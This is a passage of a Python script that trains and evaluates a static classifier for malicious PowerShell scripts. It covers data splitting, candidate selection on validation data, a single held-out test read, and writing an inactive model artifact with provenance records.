    rows: NDArray[np.float64],
    artifact_path: Path,
) -> dict[str, Any]:
    """Load the artifact back from disk and re-score training rows.

    A candidate that unpickles but cannot score fails at first inference in
    someone else's process, which is the worst possible time to find out. This
    exercises the real path -- estimator, feature order, threshold -- on rows the
    model was allowed to see, and confirms it never wrote itself anywhere a
    production model lives.
    """
    reloaded = joblib.load(artifact_path)
    names = list(reloaded["feature_names"])
    if names != list(FEATURE_NAMES):
        raise SystemExit(
            "artifact feature_names do not match the schema contract on reload"
        )
    if reloaded["schema_id"] != SCHEMA_ID:
        raise SystemExit("artifact schema_id does not match the script schema")
    if float(reloaded["threshold"]) != float(payload["threshold"]):
        raise SystemExit("artifact threshold does not match the trained threshold")

    fresh = _probabilities(payload["estimator"], rows)
    again = _probabilities(reloaded["estimator"], rows)
    scores_identical = bool(np.array_equal(fresh, again))
    if not scores_identical:
        raise SystemExit("reloaded artifact scored differently from the in-memory model")

    threshold = float(reloaded["threshold"])
    return {
        "artifact": repo_relative(artifact_path),
        "feature_names_match_contract": names == list(FEATURE_NAMES),
        "schema_id_match": reloaded["schema_id"] == SCHEMA_ID,
        "threshold_match": float(reloaded["threshold"]) == threshold,
        "scores_identical": scores_identical,
        "score_min": float(np.min(again)),
        "score_max": float(np.max(again)),
        "scores_finite": bool(np.isfinite(again).all()),
        "predicted_positive_rate": float((again >= threshold).mean()),
        "rows_scored": int(rows.shape[0]),
        "feature_count": int(rows.shape[1]),
        "activated_flag": bool(reloaded.get("activated", False)),
        "production_dir_hit": wrote_production_model_dir(artifact_path),
    }


def software_versions() -> dict[str, str]:
    from importlib.metadata import PackageNotFoundError, version

    out = {"python": platform.python_version()}
    for package in ("numpy", "scikit-learn", "xgboost", "lightgbm", "joblib"):
        try:
            out[package] = version(package)
        except PackageNotFoundError:
            out[package] = "not installed"
    return out


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="python -m scripts.ml.train_script_candidate",
        description=__doc__.splitlines()[0],
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--archive", type=Path, default=DEFAULT_ARCHIVE)
    parser.add_argument("--run-name", default=RUN_NAME)
    parser.add_argument("--output-root", type=Path, default=REPO_ROOT / "experiments")
    parser.add_argument("--record", type=Path, default=DEFAULT_RECORD)
    parser.add_argument(
        "--rebuild-cache",
        action="store_true",
        help="ignore the cached feature matrix and re-extract from the archive",
    )
    parser.add_argument(
        "--limit",
        type=int,
        default=None,
        help="development only: stop after N samples; the record reports full_corpus=false",
    )
    parser.add_argument(
        "--workers",
        type=int,
        default=1,
        help="cold-cache extraction workers across process pool; archive order and "
        "feature values are preserved, so the cache is identical for any count",
    )
    parser.add_argument(
        "--synthetic-smoke",
        action="store_true",
        help=(
            "development only: replace stages 1-2 with a balanced synthetic "
            "matrix and exercise split/selection/threshold/test/artifact "
            "unchanged. No archive is read and no real sample is classified."
        ),
    )
    parser.add_argument(
        "--self-check-only",
        action="store_true",
        help="run the pre-training gate and exit without touching the corpus",
    )
    return parser


def main(argv: Sequence[str] | None = None) -> int:
    args = build_parser().parse_args(argv)

    log("== stage 0: pre-training gate (static-only extractor, tiny fixtures)")
    check = self_check()
    log(f"   {len(check['fixtures'])} fixtures, {FEATURE_COUNT} features, static-only proven")
    if args.self_check_only:
        log(json.dumps(check, indent=2))
        return 0

    output_dir = args.output_root / args.run_name
    output_dir.mkdir(parents=True, exist_ok=True)
    cache_dir = output_dir / "cache"

    synthetic_smoke = bool(args.synthetic_smoke)
    if synthetic_smoke:
        log("== stage 1-2: synthetic smoke corpus (the archive is not read)")
        rows, matrix, kept, accounting, quality, agreement = synthetic_corpus()
        dataset_digest = "synthetic-smoke"
        provenance: dict[str, Any] = {}
        cache_manifest: dict[str, Any] = {
            "synthetic": True,
            "full_corpus": False,
            "rows": len(rows),
        }
        archive_bytes = 0
        archive_relative: str | None = None
    else:
        if not args.archive.exists():
            raise SystemExit(
                f"archive not found: {args.archive}\n"
                "run: python -m scripts.datasets.fetch_powershell_corpus"
            )
        provenance_path = args.archive.parent / "PROVENANCE.json"
        provenance = (
            json.loads(provenance_path.read_text(encoding="utf-8"))
            if provenance_path.exists()
            else {}
        )
        dataset_digest = str(provenance.get("sha256") or "")
        if not dataset_digest:
            dataset_digest = sha256_file(args.archive)
        if provenance and int(provenance.get("bytes", -1)) != args.archive.stat().st_size:
            raise SystemExit(
                "archive size does not match its provenance record; re-fetch it"
            )
        archive_bytes = int(args.archive.stat().st_size)
        archive_relative = repo_relative(args.archive)

        log("== stage 1: feature extraction")
        matrix, rows, cache_manifest = build_cache(
            args.archive,
            cache_dir,
            dataset_digest,
            limit=args.limit,
            force=args.rebuild_cache,
            workers=max(args.workers, 1),
        )

        log("== stage 2: quality check and deduplication")
        kept, accounting = deduplicate(rows)
        quality = dataset_quality(rows, kept)
        agreement = script_type_agreement(rows, kept)
        log(
            f"   {accounting['rows_before_deduplication']:,} rows -> "
            f"{accounting['rows_after_deduplication']:,} after dedup "
            f"({accounting['duplicates_removed']:,} duplicates, "
            f"{accounting['label_conflict_rows_excluded']:,} label conflicts)"
        )
        log(
            "   detected-type agreement with dataset metadata: "
            f"{agreement['agreement_rate']:.4f}"
        )

    X = np.asarray(matrix[kept], dtype=np.float64)
    y = np.asarray([int(rows[int(i)]["label"]) for i in kept], dtype=np.int64)
    if X.shape != (kept.size, FEATURE_COUNT):
        raise SystemExit(f"matrix shape {X.shape} disagrees with {kept.size} kept rows")

    log("== stage 3: split")
    bundle = build_bundle(y, seed=SEED, accounting=accounting)
    assert_both_classes(y, bundle)
    sizes = bundle.sizes()
    positives = bundle.positives(y)
    log(f"   {sizes} positives={positives} fingerprint={bundle.fingerprint()}")

    X_train, X_validation = X[bundle.train], X[bundle.validation]
    y_train, y_validation = y[bundle.train], y[bundle.validation]

    log("== stage 4: fit 3 fixed configurations (selection on validation only)")
    ledger = bundle.ledger
    candidate_results: list[dict[str, Any]] = []
    fitted: dict[str, Any] = {}
    params_by_name: dict[str, dict[str, Any]] = {}
    for spec in CANDIDATES:
        name = str(spec["name"])
        log(f"   fitting {name} ...")
        model, params, elapsed, best_iteration = fit_candidate(
            spec, X_train, y_train, X_validation, y_validation, seed=SEED
        )
        probabilities = _probabilities(model, X_validation)
        choice = select_threshold(y_validation, probabilities)
        validation_metrics = binary_metrics(
            y_validation, probabilities, threshold=choice.value
        )
        ledger.record(
            decision="model_selection",
            split="validation",
            detail=(
                f"scored candidate {name}; MCC {validation_metrics.mcc:.6f}, "
                f"AUC {validation_metrics.roc_auc:.6f} on validation only"
            ),
        )
        ledger.record(
            decision="threshold_selection",
            split="validation",
            detail=(
                f"{name}: threshold {choice.value:.7f} by {choice.objective} from "
                f"{choice.candidates_considered} validation candidates"
            ),
        )
        candidate_results.append(
            {
                "name": name,
                "model_type": str(spec["model_type"]),
                "role": str(spec["role"]),
                "rationale": str(spec["rationale"]),
                "params": params,
                "early_stopping_rounds": spec.get("early_stopping_rounds"),
                "best_iteration": best_iteration,
                "train_seconds": round(elapsed, 3),
                "threshold": choice.value,
                "threshold_objective": choice.objective,
                "threshold_selected_on": "validation",
                "validation_metrics": validation_metrics.to_dict(),
                "train_metrics": evaluate_candidate(
                    name, model, X_train, y_train, threshold=choice.value
                ).to_dict(),
                "feature_importance": _feature_importance(model, list(FEATURE_NAMES)),
            }
        )
        fitted[name] = model
        params_by_name[name] = params
        log(
            f"     val MCC {validation_metrics.mcc:.6f}  AUC "
            f"{validation_metrics.roc_auc:.6f}  thr {choice.value:.7f}  "
            f"{elapsed:.1f}s"
        )

    ranked = sorted(
        candidate_results,
        key=lambda c: (
            c["validation_metrics"]["mcc"],
            c["validation_metrics"]["roc_auc"],
        ),
        reverse=True,
    )
    winner = ranked[0]
    ledger.record(
        decision="model_selection",
        split="validation",
        detail=(
            f"selected {winner['name']!r} on {SELECTION_METRIC} "
            f"(val MCC {winner['validation_metrics']['mcc']:.6f}); runner-up "
            f"{ranked[1]['name'] if len(ranked) > 1 else 'n/a'}"
        ),
    )
    model = fitted[winner["name"]]
    threshold = float(winner["threshold"])
    log(f"   selected: {winner['name']}  threshold={threshold:.7f}")

    X_test = X[bundle.test]
    y_test = y[bundle.test]

    log("== stage 5: single read of the held-out test split")
    test_probabilities = _probabilities(model, X_test)
    bundle.test_rows(
        purpose=TestPurpose.FINAL_EVALUATION,
        decision="final_evaluation",
        detail=(
            "single read of the held-out script test split for the selected "
            "candidate at its already-chosen threshold; no parameter, feature "
            "or threshold was chosen with knowledge of these rows"
        ),
    )
    test_metrics = binary_metrics(y_test, test_probabilities, threshold=threshold)
    assert_test_untouched(ledger, allow=1)
    log(
        f"   test MCC {test_metrics.mcc:.6f}  AUC {test_metrics.roc_auc:.6f}  "
        f"F1 {test_metrics.f1:.6f}  FPR {test_metrics.false_positive_rate:.6f}  "
        f"FNR {test_metrics.false_negative_rate:.6f}"
    )

    trained_at = datetime.now(timezone.utc).isoformat()
    provenance_block = {
        "experiment_id": EXPERIMENT_ID,
        "run_name": args.run_name,
        "dataset_identity": DATASET_NAME,
        "dataset_source": DATASET_URL,
        "dataset_digest": dataset_digest,
        "dataset_archive_bytes": archive_bytes,
        "dataset_archive": archive_relative,
        "full_corpus": bool(cache_manifest.get("full_corpus", True)),
        "rows_total": len(rows),
        "schema_id": SCHEMA_ID,
        "schema_version": SCHEMA_VERSION,
        "n_features": FEATURE_COUNT,
        "split_strategy": "stratified_random_after_deduplication",
        "split_description": bundle.description,
        "split_sizes": sizes,
        "split_positives": positives,
        "split_fingerprint": bundle.fingerprint(),
        "random_seed": SEED,
        "selection_metric": SELECTION_METRIC,
        "selection_tie_break": SELECTION_TIE_BREAK,
        "threshold": {
            "value": threshold,
            "objective": THRESHOLD_OBJECTIVE,
            "selected_on": "validation",
        },
        "row_accounting": dict(accounting),
        "trained_at": trained_at,
        "activated": False,
        "production_dir_hit": False,
        "synthetic_smoke": synthetic_smoke,
        "held_out_test_read_count": 1,
        "test_used_for_selection": False,
        "ledger": ledger.to_dict(),
        "feature_importance_top": dict(
            sorted(
                winner["feature_importance"].items(), key=lambda kv: -kv[1]
            )[:15]
        ),
        "software": software_versions(),
    }

    payload = {
        "estimator": model,
        "feature_names": list(FEATURE_NAMES),
        "schema_id": SCHEMA_ID,
        "schema_version": SCHEMA_VERSION,
        "threshold": threshold,
        "threshold_objective": THRESHOLD_OBJECTIVE,
        "model_type": winner["model_type"],
        "params": params_by_name[winner["name"]],
        "seed": SEED,
        "dataset_digest": dataset_digest,
        "validation_metrics": winner["validation_metrics"],
        "test_metrics": test_metrics.to_dict(),
        "trained_at": trained_at,
        "activated": False,
        "provenance": provenance_block,
    }
    artifact_path = output_dir / f"{args.run_name}.joblib"
    artifact_model_sha256 = model_payload_digest(payload)
    joblib.dump(payload, artifact_path)
    artifact_sha256 = sha256_file(artifact_path)
    log(f"   artifact: {repo_relative(artifact_path)}")

    sidecar = build_sidecar(payload)
    sidecar_path = output_dir / f"{CANDIDATE_NAME}.sidecar.json"
    sidecar_path.write_text(json.dumps(sidecar, indent=2) + "\n", encoding="utf-8")

    log("== stage 6: round-trip smoke check")
    smoke = smoke_check(payload, X_train[:512], artifact_path)
    log(
        f"   scores_identical={smoke['scores_identical']} "
        f"schema_id_match={smoke['schema_id_match']} "
        f"activated={smoke['activated_flag']} "
        f"production_dir_hit={smoke['production_dir_hit']}"
    )

    groups = {
        "file_text_statistics": len(FILE_STATS),
        "lexical_statistics": len(LEXICAL),
        "entropy_encoding": len(ENCODING),
        "obfuscation": len(OBFUSCATION),
        "powershell_indicators": len(POWERSHELL),
        "type_detection": len(DETECTION),
        "provenance_signals": len(PROVENANCE_SIGNALS),
    }
    if sum(groups.values()) != FEATURE_COUNT:
        raise SystemExit(
            f"feature groups total {sum(groups.values())} but the contract "
            f"declares {FEATURE_COUNT}; the record would describe a schema the "
            "extractor does not produce"
        )

    provenance_block["artifact_sha256"] = artifact_sha256
    provenance_block["artifact_model_sha256"] = artifact_model_sha256
    (output_dir / "provenance.json").write_text(
        json.dumps(provenance_block, indent=2) + "\n", encoding="utf-8"
    )
    (output_dir / "self_check.json").write_text(
        json.dumps(check, indent=2) + "\n", encoding="utf-8"
    )

    record = {
        "experiment_id": EXPERIMENT_ID,
        "run_name": args.run_name,
        "generated_utc": datetime.now(timezone.utc).isoformat(),
        "synthetic_smoke": synthetic_smoke,
        "objective": (
            "establish the first defensible script ML capability: dataset, "
            "static feature schema, and a first evaluated candidate"
        ),
        "dataset": {
            "name": DATASET_NAME,
            "source": DATASET_URL,
            "archive_url": ARCHIVE_URL,
            "archive": archive_relative,
            "archive_bytes": archive_bytes,
            "digest": dataset_digest,
            "digest_algorithm": "sha256",
            "label_convention": {"0": "benign", "1": "malicious"},
            "label_source": (
                "the dataset's own directory labels, carried verbatim; no label "
                "was created, edited or inferred by this sprint"
            ),
            "supported_script_types": list(SUPPORTED_SCRIPT_TYPES),
            "license": (
                "no license file is declared on the dataset card; usage terms "
                "are therefore the publisher's default (all rights reserved) and "
                "this is recorded as a limitation rather than assumed away"
            ),
            "provenance_record": provenance,
            "cache_manifest": cache_manifest,
        },
        "dataset_quality": quality,
        "deduplication": accounting,
        "script_type_detection": agreement,
        "split": {
            "strategy": "stratified_random_after_deduplication",
            "seed": SEED,
            "fractions": dict(SPLIT_FRACTIONS),
            "sizes": sizes,
            "positives": positives,
            "fingerprint": bundle.fingerprint(),
            "description": bundle.description,
            "report": bundle.extra,
        },
        "features": {
            "schema_id": SCHEMA_ID,
            "schema_version": SCHEMA_VERSION,
            "feature_count": FEATURE_COUNT,
            "feature_names": list(FEATURE_NAMES),
            "dtype": "float64",
            "extractor": "malguard.ml.script_features.extract_script_features",
            "groups": groups,
            "missing_value_policy": (
                "every key is always present and finite; an empty input yields "
                "0.0 for every measurement rather than an absent key"
            ),
            "reused_pe_apk_schema": False,
        },
        "training": {
            "seed": SEED,
            "max_candidates": len(CANDIDATES),
            "search": (
                "none: three fixed configurations including the baseline; no "
                "grid, random or Bayesian search was performed"
            ),
            "candidates": candidate_results,
            "selection_metric": SELECTION_METRIC,
            "selection_tie_break": SELECTION_TIE_BREAK,
            "selected": winner["name"],
            "selection_split": "validation",
            "threshold_selection_split": "validation",
        },
        "validation_metrics": winner["validation_metrics"],
        "test_metrics": test_metrics.to_dict(),
        "candidate": {
            "name": CANDIDATE_NAME,
            "version": CANDIDATE_VERSION,
            "artifact": repo_relative(artifact_path),
            "artifact_sha256": artifact_sha256,
            "artifact_model_sha256": artifact_model_sha256,
            "sidecar": repo_relative(sidecar_path),
            "capability": CAPABILITY,
            "supported_format": SUPPORTED_FORMAT,
            "supported_script_types": list(SUPPORTED_SCRIPT_TYPES),
            "status": "experimental_candidate",
            "is_active": False,
            "activation": sidecar["activation"],
            "routing_changed": False,
        },
        "security": {
            "all_analysis_static": True,
            "samples_executed": 0,
            "subprocess_calls": 0,
            "raw_script_contents_stored": False,
            "extractor_static_only_proof": check["no_execution"],
            "self_check": check,
        },
        "smoke_test": smoke,
        "provenance": provenance_block,
    }
    args.record.parent.mkdir(parents=True, exist_ok=True)
    args.record.write_text(json.dumps(record, indent=2) + "\n", encoding="utf-8")
    log(f"   record: {repo_relative(args.record)}")
    log("== SCRIPT_CANDIDATE_CREATED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
